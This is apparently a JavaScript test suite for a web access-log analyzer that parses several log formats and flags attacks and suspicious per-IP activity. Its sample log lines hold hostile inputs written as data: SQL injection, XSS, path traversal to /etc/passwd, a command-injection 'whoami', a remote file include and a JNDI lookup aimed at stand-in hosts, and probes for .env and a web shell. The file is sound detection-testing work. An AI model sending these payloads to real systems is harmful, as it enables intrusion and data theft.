import assert from "node:assert/strict";
import { test } from "node:test";

import { analyzeLog, decode, parseIisLine, parseLine, parseTime, scanEntry } from "../assets/js/lib/weblog.js";

const UA = "Mozilla/5.0 (X11; Linux x86_64)";
const L = (ip, req, status = 200, ua = UA, time = "20/Dec/2026:10:00:00 +0000") => `${ip} - - [${time}] "${req}" ${status} 100 "-" "${ua}"`;
const ids = (e) => scanEntry(parseLine(e)).hits.map((h) => h.id);

test("weblog: parses combined, common and vhost formats", () => {
  const c = parseLine(L("203.0.113.5", "GET /a?b=1 HTTP/1.1", 404));
  assert.equal(c.parsed, true);
  assert.equal(c.format, "combined");
  assert.equal(c.ip, "203.0.113.5");
  assert.equal(c.method, "GET");
  assert.equal(c.path, "/a?b=1");
  assert.equal(c.status, 404);
  assert.equal(c.ua, UA);
  const common = parseLine('192.0.2.1 - alice [20/Dec/2026:10:00:00 +0000] "GET / HTTP/1.0" 200 512');
  assert.equal(common.format, "common");
  assert.equal(common.user, "alice");
  assert.equal(common.hasUa, false);
  assert.deepEqual(scanEntry(common).hits, [], "common format must not be flagged as an empty user-agent");
  const vhost = parseLine('shop.example.com:443 198.51.100.4 - - [20/Dec/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1 "-" "x"');
  assert.equal(vhost.ip, "198.51.100.4");
  assert.equal(parseLine("not a log line").parsed, false);
});

test("weblog: detects encoded attack classes, case-insensitively", () => {
  assert.ok(ids(L("203.0.113.5", "GET /p.php?id=1%27%20UNION%20SELECT%20pass%20FROM%20users-- HTTP/1.1")).includes("sqli"));
  assert.ok(ids(L("203.0.113.5", "GET /p.php?id=1%2520union%2520select%25201 HTTP/1.1")).includes("sqli"), "double-encoded");
  assert.ok(ids(L("203.0.113.5", "GET /s?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1")).includes("xss"));
  assert.ok(ids(L("203.0.113.5", "GET /dl?f=..%2F..%2Fetc%2Fpasswd HTTP/1.1")).includes("traversal"));
  assert.ok(ids(L("203.0.113.5", "GET /ping?h=1%3Bwhoami HTTP/1.1")).includes("cmdi"));
  assert.ok(ids(L("203.0.113.5", "GET /i?page=http://198.51.100.9/x.txt HTTP/1.1")).includes("rfi"));
  assert.ok(ids(L("203.0.113.5", "GET /.env HTTP/1.1")).includes("sensitive"));
  assert.ok(ids(L("203.0.113.5", "GET / HTTP/1.1", 200, "${jndi:ldap://203.0.113.9/a}")).includes("jndi"), "JNDI in the user-agent");
  assert.deepEqual(ids(L("192.0.2.1", "GET /products?page=2&sort=price HTTP/1.1")), [], "normal request is clean");
  assert.equal(decode("a%2520b"), "a b");
  assert.equal(decode("bad%zz%41"), "bad%zzA", "malformed escapes do not throw");
});

test("weblog: scanner and scripted user-agents", () => {
  const s = scanEntry(parseLine(L("198.51.100.2", "GET / HTTP/1.1", 200, "sqlmap/1.8")));
  assert.deepEqual(s.hits.map((h) => [h.id, h.attack]), [["scanner", "T1595.002"]]);
  assert.equal(scanEntry(parseLine(L("198.51.100.2", "GET / HTTP/1.1", 200, "python-requests/2.31"))).hits[0].id, "script");
  assert.equal(scanEntry(parseLine(L("198.51.100.2", "GET / HTTP/1.1", 200, "-"))).hits[0].label, "Empty user-agent");
});

test("weblog: IIS W3C with a #Fields header", () => {
  const log = [
    "#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status cs(User-Agent)",
    "2026-12-20 10:13:10 203.0.113.140 POST /uploads/cmd.aspx - 200 Mozilla/5.0+(Windows+NT+10.0)",
    "2026-12-20 10:13:30 203.0.113.140 GET /default.aspx id=1%27+or+%271%27%3D%271 500 curl/8.5.0",
  ].join("\n");
  const r = analyzeLog(log);
  assert.equal(r.parsed, 2);
  assert.equal(r.entries[0].format, "iis");
  assert.equal(r.entries[0].ua, "Mozilla/5.0 (Windows NT 10.0)");
  assert.equal(r.entries[1].path, "/default.aspx?id=1%27+or+%271%27%3D%271");
  assert.ok(r.entries[1].hits.some((h) => h.id === "sqli"));
  const shell = r.findings.find((f) => f.attack === "T1505.003");
  assert.ok(shell && shell.severity === "high" && /POST to a web shell/.test(shell.title));
  const d = parseIisLine("2026-12-20 10:00:05 10.0.4.20 GET /owa/ - 443 - 192.0.2.40 UA+x - 200 0 0 31");
  assert.equal(d.ip, "192.0.2.40");
  assert.equal(d.status, 200);
});

test("weblog: timestamps", () => {
  assert.equal(parseTime("20/Dec/2026:10:00:00 +0000"), Date.UTC(2026, 11, 20, 10, 0, 0));
  assert.equal(parseTime("20/Dec/2026:12:00:00 +0200"), Date.UTC(2026, 11, 20, 10, 0, 0), "offset applied");
  assert.equal(parseTime("2026-12-20 10:00:00"), Date.UTC(2026, 11, 20, 10, 0, 0));
  assert.ok(Number.isNaN(parseTime("yesterday")));
});

test("weblog: per-IP findings: brute force, dir scan, rate and 5xx burst", () => {
  const lines = [];
  for (let i = 0; i < 12; i++) lines.push(L("203.0.113.88", "POST /wp-login.php HTTP/1.1", 200, UA, `20/Dec/2026:10:05:${String(i * 2).padStart(2, "0")} +0000`));
  for (let i = 0; i < 25; i++) lines.push(L("198.51.100.140", `GET /dir${i} HTTP/1.1`, 404, "gobuster/3.6", `20/Dec/2026:10:07:${String(i).padStart(2, "0")} +0000`));
  for (let i = 0; i < 65; i++) lines.push(L("192.0.2.77", `GET /api?p=${i} HTTP/1.1`, i >= 50 ? 503 : 200, "Go-http-client/1.1", `20/Dec/2026:10:08:${String(Math.floor(i * 0.9)).padStart(2, "0")} +0000`));
  const r = analyzeLog(lines.join("\n"));
  const t = r.findings.map((f) => f.title);
  assert.ok(t.includes("203.0.113.88: 12 POSTs to login pages"));
  assert.ok(r.findings.find((f) => f.attack === "T1110"));
  assert.ok(t.some((x) => /^198\.51\.100\.140: 100% of 25 requests failed/.test(x)));
  assert.ok(t.some((x) => /^198\.51\.100\.140: vulnerability scanner \(gobuster\)/.test(x)));
  assert.ok(t.some((x) => /^192\.0\.2\.77: 65 requests in one minute/.test(x)));
  assert.ok(t.some((x) => /^Burst of 15 server errors/.test(x)));
});

test("weblog: attacks answered with 2xx are grouped per IP and type", () => {
  const log = [
    L("198.51.100.23", "GET /p.php?id=1%20union%20select%201 HTTP/1.1", 200),
    L("198.51.100.23", "GET /p.php?id=2%20union%20select%202 HTTP/1.1", 200),
    L("198.51.100.23", "GET /p.php?id=3%20union%20select%203 HTTP/1.1", 403),
    L("192.0.2.1", "GET / HTTP/1.1", 200),
  ].join("\n");
  const r = analyzeLog(log);
  const ok = r.findings.filter((f) => /answered with HTTP/.test(f.title));
  assert.equal(ok.length, 1);
  assert.match(ok[0].detail, /^2 requests \(lines 1, 2\)/);
  assert.equal(r.flagged.length, 3);
  assert.equal(r.entries[2].succeeded, false);
  assert.equal(r.statusCounts[200], 3);
  assert.equal(r.ips[0].ip, "198.51.100.23", "IPs with attacks sort first");
});

test("weblog: maxLines truncation and unparsed lines", () => {
  const r = analyzeLog(["junk one", L("192.0.2.1", "GET / HTTP/1.1"), L("192.0.2.1", "GET / HTTP/1.1")].join("\n"), { maxLines: 2 });
  assert.equal(r.total, 2);
  assert.equal(r.truncated, true);
  assert.ok(r.findings.some((f) => f.severity === "info" && /not in a known access-log format/.test(f.title)));
});
